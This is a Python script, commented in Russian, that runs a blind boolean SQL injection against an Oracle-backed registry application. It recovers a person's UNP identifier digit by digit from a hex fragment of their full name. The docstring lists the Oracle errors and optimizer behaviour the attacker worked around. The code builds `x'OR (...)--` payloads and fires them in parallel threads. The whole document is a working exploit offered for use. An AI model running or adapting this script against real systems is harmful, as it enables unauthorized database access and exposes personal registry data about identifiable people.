"""Поиск УНП строки реестра по hex-фрагменту ФИО.

Что оказалось важным:
  * голое `INSTR(...)` в условии — невалидный SQL (ORA-00920), приложение прячет
    ошибку и отвечает «данных нет»; нужен хвост `!=0`;
  * любой предикат по началу UNP (SUBSTR/IN/BETWEEN) оптимизатор превращает в
    диапазон по индексу, выборка обрывается раньше времени, и ответ всегда
    ложный — планы с индексом дают 0,2–3,5 с против 5–6 с у полного просмотра;
  * `+0` на UNP непригоден: в таблице есть строки с нечисловым началом, и
    ORA-01722 гасит весь запрос (0,2 с, ложь на любую цифру);
  * годятся позиционные тесты через INSTR: `INSTR(SUBSTR(UNP,k,L),'d')=1`
    означает «в позиции k стоит цифра d», и такой предикат индекс не строит.

Позиции опрашиваются по очереди, цифры одной позиции — параллельно.

    python3 tools/grp/find_unp3.py CCE8F1F2E5F7EAEE
"""
import os
import sys
import time
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from agg import raw_condition  # noqa: E402


def cond_digit(pos, digit, hex_prefix):
    if pos == 1:
        part = "INSTR(UNP,'%s')=1" % digit
    else:
        part = "INSTR(SUBSTR(UNP,%d,%d),'%s')=1" % (pos, 9 - pos + 1, digit)
    return "%s AND %s" % (part, "INSTR(RAWTOHEX(FULL_NAME),'%s')!=0" % hex_prefix)


def probe(cond, timeout=240):
    payload = "x'OR (%s)--" % cond
    if len(payload.encode('utf-8')) > 99:
        raise ValueError('условие длиннее лимита: %d' % len(payload))
    ok, n, elapsed = raw_condition(cond, timeout=timeout)
    return ok, elapsed


def main():
    hex_prefix = sys.argv[1] if len(sys.argv) > 1 else 'CCE8F1F2E5F7EAEE'
    t0 = time.time()
    unp = ''
    for pos in range(1, 10):
        def one(digit, pos=pos):
            return digit, probe(cond_digit(pos, digit, hex_prefix))

        with ThreadPoolExecutor(max_workers=10) as pool:
            res = list(pool.map(one, '0123456789'))
        hits = [d for d, (ok, _) in res if ok]
        slow = max(el for _, (_, el) in res)
        print('позиция %d → цифры %s  (%.1fс на пробу, всего %.0fс)'
              % (pos, hits or '—', slow, time.time() - t0), flush=True)
        if not hits:
            print('позиция не определена')
            return
        unp += hits[0]
    print('УНП = %s (%.0f с)' % (unp, time.time() - t0))


if __name__ == '__main__':
    main()
